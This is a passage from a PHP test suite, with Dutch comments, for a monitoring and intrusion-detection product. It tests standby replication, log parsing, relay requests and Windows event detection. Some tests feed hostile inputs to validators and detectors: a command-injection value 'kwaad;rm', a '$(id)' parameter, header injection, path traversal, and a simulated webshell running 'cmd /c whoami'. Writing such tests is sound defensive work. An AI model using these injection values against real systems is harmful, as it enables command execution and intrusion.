save_setting('reserve_build_busy', date('Y-m-d H:i:s', $cwNow - 60));
$cwBusy = Reserve::copyWhy($cwNow);
save_setting('reserve_build_busy', '');
save_setting('reserve_build_try', date('Y-m-d H:i:s', $cwNow - 60));
$cwTrying = Reserve::copyWhy($cwNow);
save_setting('reserve_build_error', 'mysqldump: fout');
$cwErr = Reserve::copyWhy($cwNow);
ok($cwSeen !== null && str_contains($cwSeen, 'dag') && $cwNever !== null && str_contains($cwNever, 'nog niet aan de kopie')
    && $cwStuck !== null && str_contains($cwStuck, 'niet meer aan de kopie') && $cwBusy !== null && str_contains($cwBusy, 'nog bezig')
    && $cwTrying === null && $cwErr === null,
    'Standby: de Active zegt waarom er geen kleine kopie is (Standby weg, cron komt er niet aan toe, nog bezig; een fout staat er al)');
foreach ($cwKeep as $k => $v) {
    save_setting($k, $v);
}
// 1.432.2: welke agents het adres van de Standby kunnen gebruiken, per soort agent
ok(AgentCrypto::reserveCapable('0.56.0', 'linux-go') && !AgentCrypto::reserveCapable('0.37.0', 'linux-go') && AgentCrypto::reserveCapable('0.6.0', 'windows')
    && !AgentCrypto::reserveCapable('0.5.0', 'windows') && AgentCrypto::reserveCapable('1.111.0', 'linux') && !AgentCrypto::reserveCapable('1.110.0', null)
    && !AgentCrypto::reserveCapable('0.56.0', 'linux') && !AgentCrypto::reserveCapable(null, 'linux-go'),
    'Standby: de Go-agent (0.38.0+) en de Windows-agent (0.6.0+) tellen mee en krijgen het adres, niet alleen bash-agents 1.111.0+');
// 1.432.0: problemen in de grafiek van een check: precies begin, heen en weer samengevoegd, nog bezig
$mk = static fn(array $l): array => array_map(static fn($x) => ['t' => $x[0], 's' => $x[1], 'v' => $x[2]], $l);
$inc = Stats::incidents($mk([[1000, 0, 5], [1060, 1, 80], [1120, 2, 95], [1180, 0, 10], [1600, 1, 82], [1660, 0, 9],
    [5000, 0, 8], [5060, 3, null], [5120, 2, 97], [5180, 2, 99]]));
ok(count($inc) === 2 && $inc[0]['start'] === 1060 && $inc[0]['end'] === 1660 && $inc[0]['worst'] === 2
    && $inc[0]['peak_t'] === 1120 && $inc[0]['peak_v'] === 95.0 && $inc[0]['flips'] === 3,
    'grafiek: wissels binnen 15 min zijn één probleem, met het begin, het einde, de piek en hoe vaak heen en weer');
ok($inc[1]['start'] === 5120 && $inc[1]['end'] === null && $inc[1]['peak_v'] === 99.0 && Stats::incidents($mk([[1, 0, 1], [2, 3, null]])) === [],
    'grafiek: een probleem dat nog bezig is heeft geen einde; UNKNOWN is geen probleem');
// 1.431.0: publieke adressen van je netwerk, alleen op de Standby
ReservePub::$resolver = static fn(string $n): array => $n === 'thuis.voorbeeld.nl' ? ['198.51.100.7'] : [];
ReservePub::reset();
$rpOld = (string) setting('standby_pub', '');
$rpRole = (string) setting('reserve_role', '');
ok(ReservePub::save('1.2.3.4/33', 'ci') !== null && ReservePub::save('*.voorbeeld.nl', 'ci') !== null && ReservePub::save('kwaad;rm', 'ci') !== null
    && ReservePub::save("203.0.113.0/29\nthuis.voorbeeld.nl, 2001:db8::1", 'ci') === null && count(ReservePub::entries()) === 3,
    'Standby: publieke adressen alleen als IP, netwerk (CIDR) of naam');
ok(ReservePub::matches('203.0.113.5') && ReservePub::matches('198.51.100.7') && ReservePub::matches('2001:db8::1') && !ReservePub::matches('198.51.100.8')
    && ReservePub::view()[1] === ['e' => 'thuis.voorbeeld.nl', 'ips' => ['198.51.100.7'], 'lan' => false], 'Standby: een naam (DDNS) wordt opgezocht, een netwerk telt in zijn geheel');
$rpHost = ['id' => (int) q('SELECT MIN(id) FROM hosts')->fetchColumn(), 'ip_lock' => 'on', 'agent_ips' => '192.168.2.10'];
save_setting('reserve_role', 'primary');
$rpPrim = AgentCrypto::ipAllowed($rpHost, '198.51.100.7');
save_setting('reserve_role', 'reserve');
$rpRes = AgentCrypto::ipAllowed($rpHost, '198.51.100.7') && !AgentCrypto::ipAllowed($rpHost, '192.0.2.99');
ok(!$rpPrim && $rpRes, 'IP-slot: het publieke adres van je netwerk telt alleen op de Standby, de Active blijft per server');
// 1.432.2: de publieke adressen komen bij elk contact mee (alleen geldige regels, alleen op de Standby)
Reserve::takePub(['pub' => "203.0.113.0/29\nkwaad;rm\nthuis.voorbeeld.nl"]);
$tpRes = (string) setting('standby_pub', '');
save_setting('reserve_role', 'primary');
Reserve::takePub(['pub' => '192.0.2.1']);
$tpPrim = (string) setting('standby_pub', '');
ok($tpRes === "203.0.113.0/29\nthuis.voorbeeld.nl" && $tpPrim === $tpRes, 'Standby: de publieke adressen komen bij elk contact mee van de Active (alleen geldige regels; de Active neemt niets over)');
ReservePub::$resolver = static fn(string $n): array => ['192.168.2.204'];
ReservePub::reset();
save_setting('standby_pub', 'rzmon.voorbeeld.nl');
ok(ReservePub::view()[0]['lan'] === true, 'Standby: een naam die hier een adres in je eigen netwerk geeft, krijgt een opmerking (eigen DNS)');
save_setting('reserve_role', $rpRole);
save_setting('standby_pub', $rpOld);
q('UPDATE hosts SET agent_ip_new = NULL, agent_ip_new_at = NULL WHERE id = ?', [$rpHost['id']]);
ReservePub::$resolver = null;
ReservePub::reset();
ok(agent_reason_header("Geweigerd: nieuw IP-adres\r\nX-Kwaad: 1") === 'Geweigerd: nieuw IP-adres X-Kwaad: 1' && mb_strlen(agent_reason_header(str_repeat('é', 300))) === 200,
    'geweigerde agent: de reden als één veilige headerregel (geen regeleinden, hooguit 200 tekens)');
foreach ($rhParts as $part) {
    @unlink(Reserve::dir() . '/' . $part['file']);
}
save_setting('reserve_hist_in', '{}');
$GLOBALS['sm_config']['backup_dir'] = $rsBkOld;

// 1.295.0: updates zijn geen aanval; isoleren bij een keten: eerst vragen
section('Updates en isoleren');
q("INSERT INTO hosts (name, address, mode, enabled) VALUES ('ci-upd', '10.0.0.91', 'agent', 1)");
$uwH = (int) db()->lastInsertId();
$uwHost = q('SELECT * FROM hosts WHERE id = ?', [$uwH])->fetch();
ok(UpdateWindow::isPkgPath('/var/tmp/dracut.Ab12Cd/initramfs/usr/bin/ls') && UpdateWindow::isPkgPath('/var/tmp/rpm-tmp.XyZ123') && !UpdateWindow::isPkgPath('/tmp/.x/kworkerd')
    && !UpdateWindow::isPkgPath('/tmp/dracut-fake/x') && UpdateWindow::isPkgEvent(['exe' => '/usr/bin/python3.9', 'comm' => 'dnf']) && UpdateWindow::isPkgEvent(['exe' => '/usr/bin/bash', 'pc' => 'rpm'])
    && !UpdateWindow::isPkgEvent(['exe' => '/usr/bin/curl', 'pc' => 'bash']),
    'update: tijdelijke mappen van dracut en rpm, programma\'s van het pakketbeheer (ook wat rpm start); de rest niet');
ok(!UpdateWindow::active($uwH), 'update: zonder pakketbeheer geen update');
UpdateWindow::note($uwHost, ['ids' => ['pkg' => time() - 60]]);
$uwA = UpdateWindow::active($uwH);
q("UPDATE agent_data SET value = ? WHERE host_id = ? AND metric = 'pkg_at'", [(string) (time() - 3 * 3600), $uwH]);
$uwRef = new ReflectionProperty(UpdateWindow::class, 'at');
$uwRef->setValue(null, []);
ok($uwA && !UpdateWindow::active($uwH), 'update: dnf deed net iets = update bezig; drie uur geleden niet meer');
save_setting('edr_iso_mode', 'ask');
$uwM1 = IsoAsk::mode($uwH);
save_setting('edr_iso_mode', 'now');
$uwM2 = IsoAsk::mode($uwH);
UpdateWindow::note($uwHost, ['ids' => ['pkg' => 0, 'pkg_busy' => 1]]);
$uwM3 = IsoAsk::mode($uwH);
q('UPDATE hosts SET maintenance_until = NOW() + INTERVAL 1 HOUR WHERE id = ?', [$uwH]);
$uwM4 = IsoAsk::mode($uwH);
q('UPDATE hosts SET maintenance_until = NULL WHERE id = ?', [$uwH]);
save_setting('edr_iso_mode', 'ask');
ok([$uwM1, $uwM2, $uwM3, $uwM4] === ['ask', 'now', 'ask', 'notify'], 'isoleren: de stand; meteen wordt eerst vragen tijdens een update; in onderhoud nooit automatisch');
$uwQ = IsoAsk::open($uwHost, null, 'Aanvalsketen: test');
$uwQ2 = IsoAsk::open($uwHost, null, 'Aanvalsketen: nog een');
$uwP = IsoAsk::pending();
$uwMine = static fn() => array_values(array_filter(IsoAsk::pending(), static fn($x) => $x['host_id'] === $uwH));
ok(is_int($uwQ) && $uwQ2 === null && count($uwMine()) === 1 && $uwMine()[0]['name'] === 'ci-upd' && IsoAsk::decide($uwQ, 'dismiss', 'ci') === null
    && $uwMine() === [] && is_string(IsoAsk::decide($uwQ, 'isolate', 'ci'))
    && !q('SELECT 1 FROM hosts WHERE id = ? AND isolate_until > NOW()', [$uwH])->fetchColumn(),
    'eerst vragen: één vraag per server, hoort zo = niet geïsoleerd, een beantwoorde vraag kan niet nog eens');
$uwQ3 = IsoAsk::open($uwHost, null, 'Aanvalsketen: niemand reageert');
q('UPDATE iso_ask SET deadline = NOW() - INTERVAL 1 MINUTE WHERE id = ?', [$uwQ3]);
ok(IsoAsk::cron() >= 1 && (bool) q('SELECT 1 FROM hosts WHERE id = ? AND isolate_until > NOW()', [$uwH])->fetchColumn()
    && q('SELECT state FROM iso_ask WHERE id = ?', [$uwQ3])->fetchColumn() === 'isolated',
    'eerst vragen: geen antwoord binnen de wachttijd = alsnog geïsoleerd');
q('DELETE FROM hosts WHERE id = ?', [$uwH]);

// 1.293.0: velden uit logregels en zoeken op een veld
section('Logs: velden');
$lf1 = LogFields::extract("2026-08-19T10:04:37+01:00 S0723 syslog-ng[1038]: syslog-ng shutting down; version='4.8.2'");
$lf2 = LogFields::extract('sshd[2911]: Failed password for invalid user admin from 203.0.113.45 port 51544 ssh2');
$lf3 = LogFields::extract('198.51.100.7 - - [19/Aug/2026:10:02:12 +0200] "GET /wp-login.php?x=1 HTTP/1.1" 404 153 "-" "curl"');
$lf4 = LogFields::extract('Nov 20 10:00:01 web01 kernel: [UFW BLOCK] IN=eth0 OUT= SRC=203.0.113.9 DPT=22 user=demo');
ok(($lf1['programma'] ?? '') === 'syslog-ng' && ($lf1['pid'] ?? '') === '1038' && ($lf1['version'] ?? '') === '4.8.2'
    && ($lf2['gebruiker'] ?? '') === 'admin' && ($lf2['ip'] ?? '') === '203.0.113.45' && ($lf2['programma'] ?? '') === 'sshd'
    && ($lf3['pad'] ?? '') === '/wp-login.php' && ($lf3['status'] ?? '') === '404' && ($lf3['methode'] ?? '') === 'GET'
    && ($lf4['programma'] ?? '') === 'kernel' && ($lf4['dpt'] ?? '') === '22' && !isset($lf4['out']) && !isset($lf4['user']) && ($lf4['gebruiker'] ?? '') === 'demo'
    && LogFields::extract('http://x.example/a?b=c') === [],
    'velden: programma en pid, gebruiker, ip, HTTP-verzoek, sleutel=waarde (niet in een URL, geen dubbele gebruiker)');
$lq = LogStore::parseQuery('failed programma=sshd -gebruiker=root ip:203.0.113.* 10:04 server:web01');
ok(count($lq['fields']) === 3 && $lq['fields'][1] === ['gebruiker', 'root', true] && in_array('10:04', $lq['words'], true) && $lq['hosts'] === ['web01']
    && LogStore::lineMatch('sshd[1]: Failed password for admin from 203.0.113.45 at 10:04', $lq)
    && !LogStore::lineMatch('sshd[1]: Failed password for root from 203.0.113.45 at 10:04', $lq)
    && !LogStore::lineMatch('cron[1]: Failed password for admin from 203.0.113.45 at 10:04', $lq)
    && !LogStore::lineMatch('sshd[1]: Failed password for admin from 198.51.100.1 at 10:04', $lq),
    'zoeken op een veld: veld=waarde, -veld=waarde (uitsluiten), veld:waarde met *, gewone woorden met een dubbele punt blijven woorden');
$lst = LogFields::stats([['server' => 'a', 'programma' => 'sshd'], ['server' => 'a', 'programma' => 'cron'], ['server' => 'b', 'programma' => 'sshd', 'x' => '1']]);
ok(array_keys($lst) === ['server', 'programma', 'x'] && $lst['programma']['top'][0] === ['sshd', 2] && $lst['server']['n'] === 2 && $lst['x']['seen'] === 1,
    'velden-kolom: vaste velden eerst, top van de waarden, aantal verschillende');

// 1.292.0: RzSense haalt op bij de relay (DMZ)
section('Relay: RzSense haalt op');
$rpId = Relay::create('ci-dmz', 'ci', null, ['pull_url' => 'https://10.9.8.7:8445', 'pull_every' => 20]);
$rpBad = Relay::create('ci-dmz2', 'ci', null, ['pull_url' => 'http://10.9.8.7:8445']);
$rpRow = is_int($rpId) ? q('SELECT * FROM hosts WHERE id = ?', [$rpId])->fetch() : [];
ok(is_int($rpId) && is_string($rpBad) && (int) $rpRow['relay_pull'] === 1 && preg_match('/^[0-9a-f]{64}$/', (string) $rpRow['relay_pull_key']) === 1
    && RelayPull::every($rpRow) === 20 && RelayPull::status($rpRow)['url'] === 'https://10.9.8.7:8445' && !isset(RelayPull::status($rpRow)['key']),
    'ophalen: relay met adres, interval en een eigen sleutel; http geweigerd; de sleutel niet in de status');
$rpK = str_repeat('a1', 32);
ok(RelayPull::sign($rpK, '1700000000', str_repeat('0', 32), '/rz/pull', '{}') === hash_hmac('sha256', "rzpull1\n1700000000\n" . str_repeat('0', 32) . "\n/rz/pull\n" . hash('sha256', '{}'), (string) hex2bin($rpK))
    && RelayPull::signResp($rpK, 'n', 'x') !== RelayPull::signResp($rpK, 'm', 'x'), 'ophalen: handtekening zoals relay.py, antwoord gebonden aan de nonce');
$rpIt = ['id' => 'abcdef0123456789', 'rts' => time(), 'ip' => '10.9.8.20', 'method' => 'POST', 'target' => 'api.php?action=agent', 'sup' => true,
    'headers' => ['X-Agent-Key' => '0123456789abcdef', 'X-Evil' => 'x', 'Content-Type' => "a\nb"], 'body' => base64_encode('{}')];
$rpJob = RelayPull::job($rpId, $rpIt);
ok($rpJob !== null && $rpJob[0] === 'agent' && $rpJob[1]['light'] && array_keys($rpJob[1]['headers']) === ['X-Agent-Key']
    && RelayPull::job($rpId, ['target' => 'api.php?action=users'] + $rpIt) === null && RelayPull::job($rpId, ['rts' => time() - 2 * 86400] + $rpIt) === null
    && RelayPull::job($rpId, ['ip' => 'nee'] + $rpIt) === null && RelayPull::job($rpId, ['target' => 'api.php?action=agent&x=$(id)'] + $rpIt) === null,
    'ophalen: alleen agentacties, geldige afzender, hooguit een dag oud, alleen bekende kopteksten; ouder rapport = alleen metingen');
$rpGz = RelayPull::bundle();
ok(str_starts_with($rpGz, "\x1f\x8b") && str_contains((string) gzdecode($rpGz), 'rzsense-relay/install-relay.sh') && isset(RelayPull::files()['agent_script'], RelayPull::files()['ping']),
    'ophalen: bundel (.tar.gz) en de bestanden die de relay zelf uitlevert');
// Een opgehaald verzoek verwerken zoals api.php: zonder geldige agent een weigering, en de relay als bron
$rpDone = RelayPull::process($rpRow, [['id' => '00112233aabbccdd', 'ident' => 'k:0123456789abcdef', 'rts' => time(), 'ip' => '10.9.8.20', 'method' => 'POST',
    'target' => 'api.php?action=agent', 'headers' => ['X-Agent-Key' => '0123456789abcdef'], 'body' => base64_encode('{"agent_version":"1.114.0"}')],
    ['id' => 'nee', 'ident' => 'x']]);
ok(count($rpDone) === 1 && $rpDone[0]['code'] >= 400 && $rpDone[0]['ident'] === 'k:0123456789abcdef',
    'ophalen: verzoek verwerkt door dezelfde code als api.php (onbekende agent: geweigerd); ongeldig verzoek overgeslagen');
q('DELETE FROM hosts WHERE id = ?', [$rpId]);

// 1.291.0: de proxy-sleutel van deze browser (Mijn account › Van buiten); zonder proxy met "alleen thuis": niets
ok(ProxyOpen::myStatus(null) === null || is_array(ProxyOpen::myStatus(null)), 'proxy-sleutel: status zonder fouten');
q("INSERT INTO proxy_tags (tag, device_id, user_id, created_at) VALUES (?, NULL, 1, NOW())", [str_repeat('ab', 16)]);
$_COOKIE['pxt'] = str_repeat('ab', 16);
$pxs = ProxyOpen::myStatus(null);
ok($pxs === null || ($pxs['cookie'] && $pxs['known'] && !$pxs['match']), 'proxy-sleutel: cookie herkend, hoort niet bij dit apparaat');
unset($_COOKIE['pxt']);
q('DELETE FROM proxy_tags WHERE tag = ?', [str_repeat('ab', 16)]);

// 1.311.0: live-aanvalsband: alleen gebeurtenissen met een IP, de juiste richting, een eigen server als bron = van binnen
section('Live-aanvalsband');
$abH = (int) q("SELECT id FROM hosts ORDER BY id LIMIT 1")->fetchColumn();
$abSrc = q("SELECT id, address FROM hosts WHERE id <> ? AND address NOT IN ('127.0.0.1', '::1', '') ORDER BY id LIMIT 1", [$abH])->fetch();
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, ip, dir, last_seen) VALUES (?, 3, 'bruteforce', 'abt1', 'Brute force test', '198.51.100.201', 'i', NOW()),
   (?, 3, 'out_country', 'abt2', 'Uitgaand test', '198.51.100.202', 'o', NOW())", [$abH, $abH]);
if ($abSrc) {
    q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, ip, dir, last_seen) VALUES (?, 4, 'lateral', 'abt3', 'Binnen test', ?, 'i', NOW())", [$abH, $abSrc['address']]);
}
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, ip, dir, last_seen) VALUES (?, 2, 'bruteforce', 'abt4', 'Te oud', '198.51.100.203', 'i', NOW() - INTERVAL 1 HOUR)", [$abH]);
$ab = Ids::band(0);
$abBy = array_column($ab['events'], null, 'ip');
ok($ab['active'] && isset($abBy['198.51.100.201']) && $abBy['198.51.100.201']['dir'] === 'i' && !$abBy['198.51.100.201']['internal'], 'aanvalsband: aanval van buiten, naar de server toe');
ok(isset($abBy['198.51.100.202']) && $abBy['198.51.100.202']['dir'] === 'o', 'aanvalsband: uitgaande verbinding heeft richting "o"');
ok(!isset($abBy['198.51.100.203']), 'aanvalsband: niets ouder dan 15 minuten');
ok(!$abSrc || (isset($abBy[$abSrc['address']]) && $abBy[$abSrc['address']]['internal'] && (int) $abBy[$abSrc['address']]['src_id'] === (int) $abSrc['id']), 'aanvalsband: eigen server als bron = van binnen, met die server');
ok(count($ab['hosts']) <= 5 && in_array($abH, array_column($ab['hosts'], 'id'), true), 'aanvalsband: hooguit 5 servers, met de aangevallen server');
q("DELETE FROM ids_incidents WHERE dkey IN ('abt1', 'abt2', 'abt3', 'abt4')");

// 1.313.0: Windows-agent: eigen nieuwste versie, en bijwerken alleen met een gebouwde en ondertekende .exe
section('Windows-agent');
if (!function_exists('agent_update_instruction')) {
    require_once SM_ROOT . '/src/api/functies.php';
}
ok(agent_latest('windows') === AGENT_WIN_LATEST && agent_latest('linux') === AGENT_LATEST && agent_latest(null) === AGENT_LATEST
    && preg_match('/^\d+\.\d+\.\d+$/', AGENT_WIN_LATEST), 'Windows-agent: eigen nieuwste versie (agent-win/VERSION)');
q("INSERT INTO hosts (name, address, mode, os) VALUES ('win-unit', '192.0.2.11', 'agent', 'windows')");
$wId = (int) db()->lastInsertId();
$wDist = SM_ROOT . '/agent-win/dist';
$wHad = is_file("$wDist/rzsense-agent.exe");
if (!$wHad) {
    q('UPDATE hosts SET agent_update_req = NOW(), agent_update_sent = NULL WHERE id = ?', [$wId]);
    $wNone = agent_update_instruction($wId, '0.0.1', ['os' => 'windows', 'update' => ['via' => 'winsvc']]);
    $wSt = (string) q('SELECT agent_update_status FROM hosts WHERE id = ?', [$wId])->fetchColumn();
    ok($wNone === null && str_contains($wSt, 'nog niet gebouwd'), 'Windows-agent: zonder gebouwde .exe geen update, wel de reden');
    @mkdir($wDist, 0755, true);
    file_put_contents("$wDist/rzsense-agent.exe", 'MZ-test');
    file_put_contents("$wDist/rzsense-agent.exe.sig", 'c2ln');
}
q('UPDATE hosts SET agent_update_req = NOW(), agent_update_sent = NULL WHERE id = ?', [$wId]);
$wIns = agent_update_instruction($wId, '0.0.1', ['os' => 'windows', 'update' => ['via' => 'winsvc']]);
ok(is_array($wIns) && $wIns['version'] === AGENT_WIN_LATEST && $wIns['exe_sha256'] === hash_file('sha256', "$wDist/rzsense-agent.exe") && !isset($wIns['agent_sha256']),
    'Windows-agent: update-opdracht met de versie van de Windows-agent en de SHA-256 van de .exe');
q('UPDATE hosts SET agent_update_req = NULL, agent_update_sent = NULL WHERE id = ?', [$wId]);
ok(agent_update_instruction($wId, AGENT_WIN_LATEST, ['os' => 'windows', 'update' => ['via' => 'winsvc']]) === null,
    'Windows-agent: op de nieuwste versie geen update (niet vergeleken met de Linux-agent)');
if (!$wHad) {
    @unlink("$wDist/rzsense-agent.exe");
    @unlink("$wDist/rzsense-agent.exe.sig");
    @rmdir($wDist);
}
q('DELETE FROM hosts WHERE id = ?', [$wId]);

// 1.314.0: Windows-agent fase 2: Windows-logboeken (Logs), logins (RDP), certificaten uit de certificaatopslag
q("INSERT INTO hosts (name, address, mode, os) VALUES ('win-unit2', '192.0.2.12', 'agent', 'windows')");
$w2 = (int) db()->lastInsertId();
$w2h = q('SELECT * FROM hosts WHERE id = ?', [$w2])->fetch();
ok(LogStore::cleanSpec('winevt', 'Microsoft-Windows-Sysmon/Operational') === 'Microsoft-Windows-Sysmon/Operational' && LogStore::cleanSpec('winevt', '../etc') === null
    && LogStore::cleanSpec('winevt', 'System') === 'System', 'Windows-logboek als logbron: geldige namen, geen paden');
LogStore::storeScan($w2, ['at' => time(), 'winevt' => [['System', 1200], ['Application', 5], ['Leeg', 0], ['../x', 3]]]);
$wf = LogStore::found($w2)['groups']['winevt'] ?? [];
$wfBy = array_column($wf, null, 'spec');
ok(count($wf) === 3 && $wfBy['System']['rec'] && $wfBy['Leeg']['quiet'] && !isset($wfBy['../x']), 'Windows-logboeken om uit te kiezen: aanbevolen, leeg, ongeldige naam weg');
q("INSERT INTO log_sources (host_id, name, kind, spec, level) VALUES (?, 'System', 'winevt', 'System', 0)", [$w2]);
$wsid = (int) db()->lastInsertId();
$wnow = time();
$wpkg = "rzlogs1\tb{$wnow}abc\t$wnow\t0\t+0100\nS\t$wsid\tok\t1\t\nL\t$wsid\t$wnow\t" . date('Y-m-d\TH:i:sP', $wnow) . " ERROR Service Control Manager[7034]: De service Spooler is onverwacht beëindigd.\n";
$wing = LogStore::ingest($w2h, $wpkg);
ok(!empty($wing['ok']) && (int) ($wing['stored'] ?? 0) === 1 && q('SELECT status FROM log_sources WHERE id = ?', [$wsid])->fetchColumn() === 'ok',
    'logpakket met een Windows-logboek: opgeslagen, bron ok');
ok(LogStore::level('2026-11-24T10:00:00+01:00 ERROR Service Control Manager[7034]: x') === 3 && LogStore::level('2026-11-24T10:00:00+01:00 WARNING Disk[51]: x') === 2,
    'niveau uit een Windows-logregel (ERROR, WARNING)');
$wa = AuthEvents::store($w2h, ['events' => [['k' => 'rdp', 'u' => 'CORP\\jan', 'ip' => '192.0.2.50', 't' => time(), 'm' => 'Negotiate']],
    'fails' => [['k' => 'rdp', 'n' => 3, 'users' => ['administrator'], 'ip' => '198.51.100.9', 't' => time()], ['k' => 'net', 'n' => 2, 'users' => ['x'], 'ip' => '198.51.100.10', 't' => time()]]]);
$wt = q('SELECT title FROM access_log WHERE host_id = ? ORDER BY id', [$w2])->fetchAll(PDO::FETCH_COLUMN);
ok($wa === 3 && str_contains(implode(' | ', $wt), 'RDP-login: CORP\\jan') && str_contains(implode(' | ', $wt), '3× mislukte RDP-login') && str_contains(implode(' | ', $wt), 'netwerk-login'),
    'logins van Windows: RDP gelukt, RDP en netwerk mislukt');
$wcert = 'cert:LocalMachine\\My\\' . str_repeat('A1', 20);
ok(Checks::agentCertSource(['target' => $wcert, 'options' => null]) === $wcert && Checks::agentCertSource(['target' => 'cert:LocalMachine\\My\\xyz', 'options' => null]) === null,
    'certificaat uit de Windows-certificaatopslag als bron voor een SSL-check');
q('DELETE FROM hosts WHERE id = ?', [$w2]);

// 1.315.0: Windows-agent fase 3: Windows-gebeurtenissen worden IDS-incidenten, brute force op RDP
$w3prev = setting('ids_enabled', '0');
save_setting('ids_enabled', '1');
q("INSERT INTO hosts (name, address, mode, os) VALUES ('win-unit3', '192.0.2.13', 'agent', 'windows')");
$w3 = (int) db()->lastInsertId();
$w3h = q('SELECT * FROM hosts WHERE id = ?', [$w3])->fetch();
q('INSERT INTO ids_state (host_id, baseline_until, fim_epoch) VALUES (?, ?, ?)', [$w3, date('Y-m-d H:i:s', time() - 60), time()]);   // leerperiode voorbij
$wt = time();
Ids::process($w3h, ['win' => [
    ['k' => 'service', 'name' => 'evilsvc', 'path' => 'C:\\Temp\\x.exe', 'user' => 'LocalSystem', 'id' => 7045, 'ch' => 'System', 't' => $wt],
    ['k' => 'group', 'name' => 'CORP\\mallory', 'group' => 'Administrators', 'user' => 'jan', 'id' => 4732, 'ch' => 'Security', 't' => $wt],
    ['k' => 'logclear', 'user' => 'mallory', 'id' => 1102, 'ch' => 'Security', 't' => $wt],
    ['k' => 'malware', 'name' => 'Trojan:Win32/Test', 'path' => 'C:\\x.exe', 'act' => 'Quarantine', 'id' => 1116, 'ch' => 'Microsoft-Windows-Windows Defender/Operational', 't' => $wt],
    ['k' => 'proc', 'name' => 'C:\\Windows\\System32\\cmd.exe', 'parent' => 'C:\\Windows\\System32\\inetsrv\\w3wp.exe', 'cmd' => 'cmd /c whoami', 'id' => 1, 'ch' => 'Microsoft-Windows-Sysmon/Operational', 't' => $wt],
    ['k' => 'onbekend'],
], 'win_av' => ['present' => true, 'on' => true, 'rt' => false, 'sig_age' => 9]], [], []);
$w3i = q('SELECT type, severity, title FROM ids_incidents WHERE host_id = ? ORDER BY id', [$w3])->fetchAll();
$w3t = array_column($w3i, 'severity', 'type');
ok(($w3t['win_service'] ?? 0) === 1 && ($w3t['win_group'] ?? 0) === 2 && ($w3t['win_logclear'] ?? 0) === 2 && ($w3t['win_malware'] ?? 0) === 2
    && ($w3t['proc_suspicious'] ?? 0) === 2 && ($w3t['win_av_off'] ?? 0) === 2 && ($w3t['win_av_old'] ?? 0) === 1,
    'Windows-gebeurtenissen worden IDS-incidenten (service, beheerdersgroep, logboek gewist, malware, webshell, Defender)');
ok(str_contains(implode(' | ', array_column($w3i, 'title')), 'w3wp.exe → cmd.exe'), 'webserver die een shell start: w3wp.exe → cmd.exe');
Ids::process($w3h, [], ['fails' => [['k' => 'rdp', 'n' => 12, 'users' => ['administrator'], 'ip' => '198.51.100.77', 't' => time()]]], []);
$w3b = q("SELECT title FROM ids_incidents WHERE host_id = ? AND type = 'bruteforce'", [$w3])->fetchColumn();
ok(is_string($w3b) && str_contains($w3b, 'Brute force op RDP vanaf 198.51.100.77'), 'brute force op RDP herkend');
q('DELETE FROM hosts WHERE id = ?', [$w3]);
save_setting('ids_enabled', $w3prev);

// 1.315.0: logbestanden op Windows (IIS, Windows Firewall) als logbron
ok(LogStore::cleanSpec('winfile', 'C:\inetpub\logs\LogFiles\W3SVC1\*.log') === 'C:\inetpub\logs\LogFiles\W3SVC1\*.log'
    && LogStore::cleanSpec('winfile', 'C:\inetpub\..\Windows\x.log') === null && LogStore::cleanSpec('winfile', '\\\\server\share\x.log') === null
    && LogStore::cleanSpec('winfile', '/var/log/x.log') === null, 'Windows-logbestand als logbron: Windows-pad, geen .. en geen netwerkpad');
q("INSERT INTO hosts (name, address, mode, os) VALUES ('win-unit4', '192.0.2.14', 'agent', 'windows')");
$w4 = (int) db()->lastInsertId();
LogStore::storeScan($w4, ['at' => time(), 'winfiles' => [['C:\inetpub\logs\LogFiles\W3SVC1\*.log', 52000, time() - 60], ['C:\Windows\System32\dns\dns.log', 10, time() - 90 * 86400], ['C:\..\x', 1, 1]]]);
$w4f = array_column(LogStore::found($w4)['groups']['winfile'] ?? [], null, 'spec');
ok(count($w4f) === 2 && $w4f['C:\inetpub\logs\LogFiles\W3SVC1\*.log']['rec'] && $w4f['C:\inetpub\logs\LogFiles\W3SVC1\*.log']['name'] === 'W3SVC1'
    && $w4f['C:\Windows\System32\dns\dns.log']['quiet'], 'Windows-logbestanden om uit te kiezen: IIS aanbevolen, oude stil, ongeldig weg');
$w4s = LogStore::save($w4, ['kind' => 'winfile', 'spec' => 'C:\inetpub\logs\LogFiles\W3SVC1\*.log']);
ok(is_int($w4s) && q('SELECT name FROM log_sources WHERE id = ?', [$w4s])->fetchColumn() === 'alle.log'
    && in_array("$w4s\tlogsrc\twinfile\tC:\\inetpub\\logs\\LogFiles\\W3SVC1\\*.log\t0", LogStore::agentLines($w4) ?: [], true) === LogStore::enabled(),
    'Windows-logbestand toevoegen en naar de agent sturen');
// 1.315.0: webaanvallen in de IIS-logs (zelfde samenvatting als nginx op Linux)
$w4prev = setting('ids_enabled', '0');
save_setting('ids_enabled', '1');
$w4h = q('SELECT * FROM hosts WHERE id = ?', [$w4])->fetch();
WebLog::process($w4h, ['swag' => ['path' => 'C:\inetpub\logs\LogFiles', 'kind' => 'iis', 'ips' => ['203.0.113.29' => [2, 1, 0, 0, 'sqlmap', ['/.env']]]]]);
ok(q("SELECT kind FROM weblog_state WHERE host_id = ? AND src = 'swag'", [$w4])->fetchColumn() === 'iis'
    && (bool) q("SELECT 1 FROM ids_incidents WHERE host_id = ? AND type = 'web_attack' AND title LIKE '%/.env%'", [$w4])->fetchColumn(), 'IIS: aanvalspad wordt een webaanval');
save_setting('ids_enabled', $w4prev);
q('DELETE FROM hosts WHERE id = ?', [$w4]);

// 1.316.0: Windows-agent fase 4: Windows-updates installeren via Updates (patchbeheer)
$p4prev = setting('patch_on', '1');
save_setting('patch_on', '1');
q("INSERT INTO hosts (name, address, mode, os, agent_version) VALUES ('win-unit5', '192.0.2.15', 'agent', 'windows', '0.3.0')");
$p4 = (int) db()->lastInsertId();
$p4h = q('SELECT * FROM hosts WHERE id = ?', [$p4])->fetch();
ok(Patch::kind($p4h) === 'windows' && str_contains((string) Patch::blocked($p4h), '0.4.0'), 'Windows: eigen soort, en Windows-agent 0.4.0 nodig');
q("UPDATE hosts SET agent_version = '0.4.0' WHERE id = ?", [$p4]);
$p4h = q('SELECT * FROM hosts WHERE id = ?', [$p4])->fetch();
$p4st = db()->prepare('INSERT INTO agent_data (host_id, metric, value, updated_at) VALUES (?, ?, ?, ?) ON DUPLICATE KEY UPDATE value = VALUES(value), updated_at = VALUES(updated_at)');
